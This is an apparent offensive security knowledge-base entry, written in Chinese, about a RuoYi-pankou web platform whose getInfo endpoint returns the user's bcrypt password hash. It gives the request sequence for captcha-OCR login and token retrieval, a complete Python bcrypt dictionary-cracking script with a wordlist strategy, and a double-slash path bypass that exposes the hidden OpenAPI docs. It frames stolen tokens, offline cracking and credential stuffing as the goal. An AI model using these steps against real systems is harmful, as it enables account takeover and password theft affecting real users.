# RuoYi-pankou /pkuser/getInfo 回显 bcrypt 密码哈希 xpwd → 离线还原

## 0. 原理
`/ruoyi-pankou/pkuser/getInfo` 返回会员本人资料时，把数据库里的密码字段 `xpwd`
（bcrypt，`$2a$10$`，cost=10）原样下发。接口本身严格按 JWT 取本人（无越权），
所以它的风险是：**拿到 token 就等于拿到可离线爆破的口令哈希**。

典型响应（已脱敏）：
```json
{"code":"200","success":true,
 "data":{"userid":"<USER>","username":"<NAME>","xpwd":"$2a$10$<REDACTED>",
         "pgid":<NUM>,"botuserid":null,"puserid":"<PARENT>"}}
```

## 1. 前置
1. 目标为 RuoYi-pankou 系（Vite SPA，`baseURL=/ruoyi-pankou`）。
2. 已复现信封客户端：
   ```
   body = {
     "encryptedKey": b64(RSA_PKCS1v15(b64(AESKey))),
     "encryptedData": b64(AES-128-CBC(JSON, AESKey, IV)),
     "iv": b64(IV)
   }
   ```
   可直接复用 kb `ruoyi-pankou-register-captcha-ocr-mass-account` 里的脚本。
3. 任意可登录会员账号（`/login/register` + 4 位图形验证码可自助注册）。
4. 本机有系统代理时必须 `trust_env=False` / `curl --noproxy '*'`，否则代理页会伪造 200。

## 2. 取 token
```
POST /ruoyi-pankou/login/getValidCode      # 加密体为空字符串
 -> data.codeimg = "data:image/jpeg;base64,..."  # ddddocr 识别 4 位

POST /ruoyi-pankou/login/validLogin
 明文: {"userid":"<USER>","pwd":"<PWD>","yzm":"<OCR>"}
 -> {"code":"200","success":true,"data":{"token":"eyJhbGciOiJIUzI1NiJ9..."}}
```
注意：该站同一账号只保留一个活跃 token，重复登录会顶掉旧 token。

## 3. 取哈希
```
POST /ruoyi-pankou/pkuser/getInfo
 加密前明文: {"token":"<JWT>"}
 -> data.xpwd 为 60 字符 $2a$10$... 即命中
```

## 4. 验真（必做）
```python
import bcrypt
assert bcrypt.checkpw(b"<PLAINTEXT>", xpwd.encode())
```
改密后再取一次，哈希应变化且仍校验通过 → 证明是真实口令哈希，不是占位串。

## 5. 离线打包还原
```python
#!/usr/bin/env python3
# usage: python3 pankou_getinfo_xpwd_crack.py hashes.json words.txt
# hashes.json: [["<account>", "$2a$10$..."], ...]
import json, sys, time, bcrypt

hashes = json.load(open(sys.argv[1]))
words  = [w.rstrip("\n") for w in open(sys.argv[2], encoding="utf-8", errors="ignore") if w.strip()]

# 正控：先把自己确知口令的账号放第一批，能命中才说明脚本/哈希对得上
t0 = time.time(); n = 0; hits = []
for w in words:
    wb = w.encode()
    for acct, h in hashes:
        n += 1
        try:
            if bcrypt.checkpw(wb, h.encode()):
                hits.append([acct, w]); print("HIT", acct, w, flush=True)
        except ValueError:
            continue                      # 哈希格式异常，跳过
    if n % 2000 == 0:
        el = time.time() - t0
        print(f"progress {n} words, {el:.1f}s, {n/el:.1f} checkpw/s, hits={hits}", flush=True)
print("done", hits)
```
词表优先级：站点/盘口品牌词 → 账号派生（账号+生日/手机尾号/123/123456）→
常见弱口令 → 行业/运营词。实测吞吐约 145~250 checkpw/s（单进程）。

## 6. 判据与边界
- 命中：`bcrypt.checkpw` 返回 True，且用该明文重新 `validLogin` 成功。
- 未命中：全表 0 命中 **不代表漏洞不成立**，只说明口令不在词表内。
- 随机口令不可行：62^8 在 250 checkpw/s 下约 2.8 万年。
- 无 IDOR：getInfo 只按 JWT 返回本人，不能读他人哈希。
  实际价值 = token 被窃（XSS/日志/代理/第三方 SDK）→ 离线还原 → 口令复用/跨站撞库。

## 7. 失败排查
| 现象 | 原因 |
|---|---|
| 统一 401/业务错误 | 信封格式错：RSA 段包的是 Base64(AESKey)，AES 用 CBC+PKCS7，iv 单独字段 |
| 前一秒可用后一秒失效 | token 被同账号新登录顶掉，或单活跃 token 过期 |
| 成功但无 `xpwd` 字段 | 非该实现/已修复版本，换个疑点继续 |
| 0 命中 | 词表没覆盖目标口令族，或样本是随机口令 |

## 8. 顺带：接口面枚举
`/ruoyi-pankou/v3/api-docs` 与 `/swagger-ui/**` 被路径级拦截（空体 404），
但多插一个斜杠 `/ruoyi-pankou//v3/api-docs` 即返回 200 完整 OpenAPI 3.0.1
（52 个接口、EncryptedRequest 信封结构、全局 Authorization 定义），
`/v3/api-docs.yaml` 亦直出；可据此筛出同类「回显字段过多」的接口。